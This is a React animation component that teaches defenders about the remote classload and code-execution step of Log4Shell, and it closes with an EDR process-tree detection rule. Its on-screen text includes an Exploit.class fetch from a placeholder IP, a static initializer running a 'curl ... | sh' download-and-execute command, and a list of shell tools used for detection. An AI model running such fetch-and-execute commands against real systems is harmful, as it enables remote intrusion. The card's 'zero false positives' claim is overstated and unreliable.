'use client';

import { useCallback } from 'react';
import gsap from 'gsap';
import { AnimeClipStage, type ClipTimelineApi } from '../../AnimeClipStage';
import { FilmBackdrop } from '../../FilmBackdrop';
import { clipPace } from '../../clipPace';

const FONT = 'ui-monospace, monospace';

const BEATS = [
  {
    id: 0,
    tag: '01',
    title: 'The victim JVM follows javaCodeBase and downloads Exploit.class over HTTP',
    story: 'Following the foreign voucher, the mailroom clerk unboxes an uninspected mechanical crate right on the desk.',
    technical: 'URLClassLoader fetches http://198.51.100.44:8080/Exploit.class (or deserializes local gadget chain).',
  },
  {
    id: 1,
    tag: '02',
    title: 'Class loading immediately runs the static initializer block inside the JVM address space',
    story: 'Opening the crate snaps a spring-loaded lever that executes the smuggler’s instructions inside the building.',
    technical: 'Exploit.<clinit>() invokes Runtime.getRuntime().exec("/bin/sh -c ...") as the application service user.',
  },
  {
    id: 2,
    tag: '03',
    title: 'java.exe spawns an unexpected interactive child shell (/bin/sh or cmd.exe)',
    story: 'A quiet accounting clerk suddenly starts barking orders through a hidden basement radio.',
    technical: 'EDR and Sysmon EID 1 / auditd execve capture ParentImage=java spawning /bin/sh → curl | bash.',
  },
  {
    id: 3,
    tag: '04',
    title: 'Parent-child process tree anomaly (java → shell) is the highest-confidence RCE detection',
    story: 'Even if network traffic is encrypted, a mailroom sorter spawning a radio operator sets off every alarm.',
    technical: 'Alert immediately on java/javaw spawning sh, bash, dash, powershell, cmd, curl, or wget.',
  },
];

const CAMERAS = [
  { id: 'WIDE', transform: 'scale(1)' },
  { id: 'CLASSLOAD', transform: 'scale(1.24) translate(102px, -18px)' },
  { id: 'CLINIT RCE', transform: 'scale(1.26) translate(-8px, -18px)' },
  { id: 'SHELL TREE', transform: 'scale(1.24) translate(-96px, -20px)' },
];

export function Log4jStep3EgressClip() {
  const build = useCallback(({ root, setBeat }: ClipTimelineApi) => {
    const q = (sel: string) => root.querySelectorAll(sel);
    const tl = gsap.timeline();

    tl.set(q('.l4s3-fetch'), { x: -34, opacity: 0.3 });
    tl.set(q('.l4s3-w1, .l4s3-w2'), { strokeDasharray: 220, strokeDashoffset: 220 });
    tl.set(q('.l4s3-mid'), { opacity: 0.28 });
    tl.set(q('.l4s3-exec'), { scale: 0.92, opacity: 0, transformOrigin: 'center center' });
    tl.set(q('.l4s3-right'), { opacity: 0.28 });
    tl.set(q('.l4s3-node'), { y: 14, opacity: 0 });
    tl.set(q('.l4s3-bar'), { opacity: 0.25, y: 12 });

    tl.addLabel('b0').call(() => setBeat(0), [], 'b0');
    tl.to(q('.l4s3-fetch'), { x: 0, opacity: 1, duration: clipPace.travel, ease: 'power2.out' }, 'b0');
    tl.to(q('.l4s3-w1'), { strokeDashoffset: 0, duration: clipPace.travel, ease: 'none' }, 'b0');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b1').call(() => setBeat(1), [], 'b1');
    tl.to(q('.l4s3-mid'), { opacity: 1, duration: 0.4, ease: 'power2.out' }, 'b1');
    tl.to(q('.l4s3-exec'), { scale: 1, opacity: 1, duration: clipPace.teach, ease: 'back.out(1.4)' }, 'b1+=0.12');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b2').call(() => setBeat(2), [], 'b2');
    tl.to(q('.l4s3-w2'), { strokeDashoffset: 0, duration: 0.72, ease: 'none' }, 'b2');
    tl.to(q('.l4s3-right'), { opacity: 1, duration: 0.4, ease: 'power2.out' }, 'b2+=0.18');
    tl.to(q('.l4s3-node'), { y: 0, opacity: 1, stagger: 0.14, duration: clipPace.teach, ease: 'power2.out' }, 'b2+=0.26');
    tl.to({}, { duration: clipPace.hold });

    tl.addLabel('b3').call(() => setBeat(3), [], 'b3');
    tl.to(q('.l4s3-bar'), { opacity: 1, y: 0, duration: clipPace.teach, ease: 'power2.out' }, 'b3');
    tl.to({}, { duration: clipPace.end });
    return tl;
  }, []);

  return (
    <AnimeClipStage
      testId="technical-clip-log4j-step3"
      stageLabel="STEP #3"
      mitreId="T1059"
      beats={BEATS}
      cameras={CAMERAS}
      build={build}
    >
      <svg
        viewBox="0 0 1200 640"
        className="block h-full w-full"
        role="img"
        aria-label="Remote Exploit.class HTTP fetch, JVM static initializer execution, and java spawning a child reverse shell"
      >
        <defs>
          <linearGradient id="l4s3-slate" x1="0" y1="0" x2="0" y2="1">
            <stop offset="0%" stopColor="#1e293b" />
            <stop offset="100%" stopColor="#09111f" />
          </linearGradient>
          <linearGradient id="l4s3-crimson" x1="0" y1="0" x2="1" y2="0">
            <stop offset="0%" stopColor="#f43f5e" />
            <stop offset="100%" stopColor="#9f1239" />
          </linearGradient>
          <linearGradient id="l4s3-amber" x1="0" y1="0" x2="1" y2="1">
            <stop offset="0%" stopColor="#fde68a" />
            <stop offset="100%" stopColor="#d97706" />
          </linearGradient>
        </defs>

        <FilmBackdrop prefix="l4s3" />

        <text x="28" y="30" fill="#94a3b8" fontSize="12" fontFamily={FONT} letterSpacing="0.12em">
          REMOTE CLASSLOAD &amp; RCE · JAVA PROCESS TREE ANOMALY
        </text>
        <text x="1172" y="30" textAnchor="end" fill="#64748b" fontSize="12" fontFamily={FONT}>
          EXPLOIT.CLASS → /BIN/SH SPAWN
        </text>

        {/* Left Bay: Remote Codebase HTTP Download */}
        <rect x="38" y="96" width="292" height="378" rx="16" fill="url(#l4s3-slate)" stroke="#f59e0b" strokeWidth="2.4" />
        <rect x="54" y="110" width="260" height="34" rx="6" fill="#451a03" stroke="#f59e0b" strokeWidth="1.2" />
        <text x="184" y="132" textAnchor="middle" fill="#fde68a" fontSize="12" fontWeight="700" fontFamily={FONT}>
          CODEBASE SERVER · TCP/8080
        </text>

        <g transform="translate(58, 168)">
          <g className="l4s3-fetch">
            <rect x="0" y="0" width="252" height="148" rx="10" fill="#180710" stroke="url(#l4s3-amber)" strokeWidth="2.4" />
            <text x="126" y="28" textAnchor="middle" fill="#fde68a" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
              GET /Exploit.class HTTP/1.1
            </text>
            <text x="126" y="54" textAnchor="middle" fill="#7dd3fc" fontSize="10.2" fontFamily={FONT}>
              200 OK · Magic: CA FE BA BE
            </text>
            <text x="126" y="80" textAnchor="middle" fill="#f8fafc" fontSize="10" fontFamily={FONT}>
              JVM URLClassLoader.defineClass()
            </text>
            <text x="126" y="106" textAnchor="middle" fill="#fda4af" fontSize="10" fontWeight="700" fontFamily={FONT}>
              Zero file written to disk (in-RAM)
            </text>
            <text x="126" y="130" textAnchor="middle" fill="#94a3b8" fontSize="9.5" fontFamily={FONT}>
              Or local Tomcat BeanFactory gadget
            </text>
          </g>
        </g>

        <rect x="58" y="336" width="252" height="118" rx="10" fill="#0f172a" stroke="#475569" strokeWidth="1.6" />
        <text x="184" y="364" textAnchor="middle" fill="#7dd3fc" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
          JDK VERSION NUANCE
        </text>
        <text x="184" y="390" textAnchor="middle" fill="#cbd5e1" fontSize="9.8" fontFamily={FONT}>
          Even with trustURLCodebase=false,
        </text>
        <text x="184" y="412" textAnchor="middle" fill="#fde68a" fontSize="9.8" fontFamily={FONT}>
          local classpath gadgets (ELProcessor)
        </text>
        <text x="184" y="434" textAnchor="middle" fill="#fca5a5" fontSize="9.8" fontFamily={FONT}>
          still achieve full RCE inside JVM
        </text>

        {/* Connector 1 */}
        <line x1="332" y1="228" x2="396" y2="228" stroke="#334155" strokeWidth="10" strokeLinecap="round" />
        <line className="l4s3-w1" x1="334" y1="228" x2="394" y2="228" stroke="#f43f5e" strokeWidth="4.5" strokeDasharray="10 6" />

        {/* Center Bay: JVM Static Initializer Execution */}
        <g transform="translate(398, 96)">
          <g className="l4s3-mid">
            <rect x="0" y="0" width="388" height="378" rx="16" fill="url(#l4s3-slate)" stroke="#f43f5e" strokeWidth="2.4" />
            <rect x="16" y="14" width="356" height="34" rx="6" fill="url(#l4s3-crimson)" stroke="#fecdd3" strokeWidth="1.2" />
            <text x="194" y="36" textAnchor="middle" fill="#fff1f2" fontSize="12" fontWeight="700" fontFamily={FONT}>
              JVM BYTECODE EXECUTION · CLINIT
            </text>

            <g transform="translate(22, 68)">
              <g className="l4s3-exec">
                <rect x="0" y="0" width="344" height="196" rx="10" fill="#090f1a" stroke="#f43f5e" strokeWidth="2.2" />
                <text x="18" y="30" fill="#fda4af" fontSize="11" fontWeight="700" fontFamily={FONT}>
                  public class Exploit {'{'}
                </text>
                <text x="34" y="58" fill="#fde68a" fontSize="10.5" fontFamily={FONT}>
                  static {'{'}
                </text>
                <text x="50" y="84" fill="#f8fafc" fontSize="10.2" fontFamily={FONT}>
                  Runtime.getRuntime().exec(
                </text>
                <text x="64" y="108" fill="#fca5a5" fontSize="10.2" fontWeight="700" fontFamily={FONT}>
                  &quot;/bin/sh -c curl http://.../s.sh|sh&quot;
                </text>
                <text x="50" y="132" fill="#f8fafc" fontSize="10.2" fontFamily={FONT}>
                  );
                </text>
                <text x="34" y="156" fill="#fde68a" fontSize="10.5" fontFamily={FONT}>
                  {'}'}
                </text>
                <text x="18" y="180" fill="#fda4af" fontSize="11" fontWeight="700" fontFamily={FONT}>
                  {'}'}
                </text>
              </g>
            </g>

            <rect x="22" y="282" width="344" height="78" rx="8" fill="#1e293b" stroke="#64748b" />
            <text x="194" y="310" textAnchor="middle" fill="#fde68a" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
              INHERITS WEB APP SERVICE PRIVILEGES
            </text>
            <text x="194" y="334" textAnchor="middle" fill="#cbd5e1" fontSize="10" fontFamily={FONT}>
              Access to app config, DB secrets, and cloud IAM roles
            </text>
          </g>
        </g>

        {/* Connector 2 */}
        <line x1="788" y1="228" x2="852" y2="228" stroke="#334155" strokeWidth="10" strokeLinecap="round" />
        <line className="l4s3-w2" x1="790" y1="228" x2="850" y2="228" stroke="#f43f5e" strokeWidth="4.5" strokeDasharray="10 6" />

        {/* Right Bay: EDR Process Tree Anomaly */}
        <g transform="translate(854, 96)">
          <g className="l4s3-right">
            <rect x="0" y="0" width="308" height="378" rx="16" fill="url(#l4s3-slate)" stroke="#f43f5e" strokeWidth="2.4" />
            <rect x="16" y="14" width="276" height="34" rx="6" fill="#0c4a6e" stroke="#38bdf8" strokeWidth="1.2" />
            <text x="154" y="36" textAnchor="middle" fill="#bae6fd" fontSize="12" fontWeight="700" fontFamily={FONT}>
              EDR PROCESS TREE · EXECVE
            </text>

            <g transform="translate(20, 68)">
              <g className="l4s3-node">
                <rect x="0" y="0" width="268" height="60" rx="8" fill="#081421" stroke="#38bdf8" strokeWidth="1.6" />
                <text x="134" y="25" textAnchor="middle" fill="#7dd3fc" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
                  java (PID 2814 · tomcat)
                </text>
                <text x="134" y="46" textAnchor="middle" fill="#94a3b8" fontSize="9.8" fontFamily={FONT}>
                  Parent: systemd (PID 1)
                </text>
              </g>
            </g>

            <g transform="translate(34, 144)">
              <g className="l4s3-node">
                <rect x="0" y="0" width="254" height="62" rx="8" fill="#180710" stroke="#f43f5e" strokeWidth="2" />
                <text x="127" y="25" textAnchor="middle" fill="#fda4af" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
                  └─ /bin/sh (PID 9104)
                </text>
                <text x="127" y="46" textAnchor="middle" fill="#fde68a" fontSize="9.8" fontFamily={FONT}>
                  ALERT: Java spawned shell!
                </text>
              </g>
            </g>

            <g transform="translate(48, 222)">
              <g className="l4s3-node">
                <rect x="0" y="0" width="240" height="60" rx="8" fill="#180710" stroke="#f59e0b" strokeWidth="1.8" />
                <text x="120" y="25" textAnchor="middle" fill="#fde68a" fontSize="10.5" fontWeight="700" fontFamily={FONT}>
                  └─ curl (PID 9108)
                </text>
                <text x="120" y="46" textAnchor="middle" fill="#cbd5e1" fontSize="9.6" fontFamily={FONT}>
                  Outbound C2 stage download
                </text>
              </g>
            </g>

            <rect x="20" y="298" width="268" height="60" rx="8" fill="#052e16" stroke="#22c55e" strokeWidth="1.6" />
            <text x="154" y="324" textAnchor="middle" fill="#86efac" fontSize="10.8" fontWeight="700" fontFamily={FONT}>
              CRITICAL SEVERITY SIGNAL
            </text>
            <text x="154" y="344" textAnchor="middle" fill="#f8fafc" fontSize="9.8" fontFamily={FONT}>
              Zero false positives on web app JVMs
            </text>
          </g>
        </g>

        {/* Bottom SIEM Rule Bar */}
        <g transform="translate(88, 506)">
          <g className="l4s3-bar">
            <rect x="0" y="0" width="1024" height="90" rx="12" fill="#1e1b4b" stroke="#818cf8" strokeWidth="2.4" />
            <rect x="18" y="18" width="158" height="54" rx="8" fill="#312e81" stroke="#a5b4fc" strokeWidth="1.6" />
            <text x="97" y="42" textAnchor="middle" fill="#e0e7ff" fontSize="12" fontWeight="700" fontFamily={FONT}>
              JAVA SHELL RCE
            </text>
            <text x="97" y="60" textAnchor="middle" fill="#fde68a" fontSize="10" fontFamily={FONT}>
              MITRE T1059
            </text>
            <text x="198" y="40" fill="#e0e7ff" fontSize="13.5" fontWeight="700" fontFamily={FONT}>
              DETECTION RULE: Trigger P1 alert whenever java/javaw spawns sh, bash, cmd, powershell, or curl
            </text>
            <text x="198" y="66" fill="#fde68a" fontSize="11.5" fontFamily={FONT}>
              Process-tree telemetry catches Log4Shell RCE regardless of HTTP obfuscation or TLS encryption
            </text>
          </g>
        </g>
      </svg>
    </AnimeClipStage>
  );
}
